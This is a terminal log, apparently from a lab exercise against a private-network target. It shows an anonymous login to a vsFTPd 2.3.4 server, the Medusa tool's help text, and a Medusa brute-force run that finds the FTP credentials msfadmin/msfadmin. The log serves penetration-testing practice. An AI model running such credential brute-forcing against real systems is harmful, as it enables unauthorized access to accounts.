ftp 192.168.56.101
Connected to 192.168.56.101.
220 (vsFTPd 2.3.4)
Name (192.168.56.101:kali): anonymous
331 Please specify the password.
Password: 
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.
ftp> pwd
Remote directory: /
ftp> ls
229 Entering Extended Passive Mode (|||61708|).
150 Here comes the directory listing.
226 Directory send OK.

tp> ls -la
229 Entering Extended Passive Mode (|||44825|).
150 Here comes the directory listing.
drwxr-xr-x    2 0        65534        4096 Mar 17  2010 .
drwxr-xr-x    2 0        65534        4096 Mar 17  2010 ..
226 Directory send OK.

---//---
Passo 2:

ftp> !pwd
/home/kali
ftp> !ls -l teste.txt
-rw-rw-r-- 1 kali kali 23 Dec 20 06:15 teste.txt
ftp> put teste.txt
local: teste.txt remote: teste.txt
229 Entering Extended Passive Mode (|||41797|).
553 Could not create file.

└─$ medusa -h
Medusa v2.3 [http://www.foofus.net] (C) JoMo-Kun / Foofus Networks <jmk@foofus.net>

medusa: option requires an argument -- 'h'
CRITICAL: Unknown error processing command-line options.
ALERT: Host information must be supplied.

Syntax: Medusa [-h host|-H file] [-u username|-U file] [-p password|-P file] [-C file] -M module [OPT]
  -h [TEXT]    : Target hostname or IP address
  -H [FILE]    : File containing target hostnames or IP addresses
  -u [TEXT]    : Username to test
  -U [FILE]    : File containing usernames to test
  -p [TEXT]    : Password to test
  -P [FILE]    : File containing passwords to test
  -C [FILE]    : File containing combo entries. See README for more information.
  -O [FILE]    : File to append log information to
  -e [n/s/ns]  : Additional password checks ([n] No Password, [s] Password = Username)
  -M [TEXT]    : Name of the module to execute (without the .mod extension)
  -m [TEXT]    : Parameter to pass to the module. This can be passed multiple times with a
                 different parameter each time and they will all be sent to the module (i.e.
                 -m Param1 -m Param2, etc.)
  -d           : Dump all known modules
  -n [NUM]     : Use for non-default TCP port number
  -s           : Enable SSL
  -g [NUM]     : Give up after trying to connect for NUM seconds (default 3)
  -r [NUM]     : Sleep NUM seconds between retry attempts (default 3)
  -R [NUM]     : Attempt NUM retries before giving up. The total number of attempts will be NUM + 1.
  -c [NUM]     : Time to wait in usec to verify socket is available (default 500 usec).
  -t [NUM]     : Total number of logins to be tested concurrently
  -T [NUM]     : Total number of hosts to be tested concurrently
  -L           : Parallelize logins using one username per thread. The default is to process 
                 the entire username before proceeding.
  -f           : Stop scanning host after first valid username/password found.
  -F           : Stop audit after first valid username/password found on any host.
  -b           : Suppress startup banner
  -q           : Display module's usage information
  -v [NUM]     : Verbose level [0 - 6 (more)]
  -w [NUM]     : Error debug level [0 - 10 (more)]
  -V           : Display version
  -Z [TEXT]    : Resume scan based on map of previous scan


                                                                             
┌──(kali㉿kali)-[~]
└─$ echo "msfadmin" > ftp-users.txt
                                                                             
┌──(kali㉿kali)-[~]
└─$ printf "123456\npassword\nadmin\nmsfadmin\n" > ftp-passwords.txt
                                                                             
┌──(kali㉿kali)-[~]
└─$ medusa -h 192.168.56.101 -U ftp-users.txt -P ftp-passwords.txt -M ftp -t 2 -f
Medusa v2.3 [http://www.foofus.net] (C) JoMo-Kun / Foofus Networks <jmk@foofus.net>

2026-12-20 12:42:56 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: msfadmin (1 of 1, 0 complete) Password: password (1 of 4 complete)
2026-12-20 12:42:56 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: msfadmin (1 of 1, 0 complete) Password: 123456 (2 of 4 complete)
2026-12-20 12:42:56 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: msfadmin (1 of 1, 0 complete) Password: msfadmin (3 of 4 complete)
2026-12-20 12:42:56 ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]
2026-12-20 12:42:59 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: msfadmin (1 of 1, 1 complete) Password: admin (4 of 4 complete)
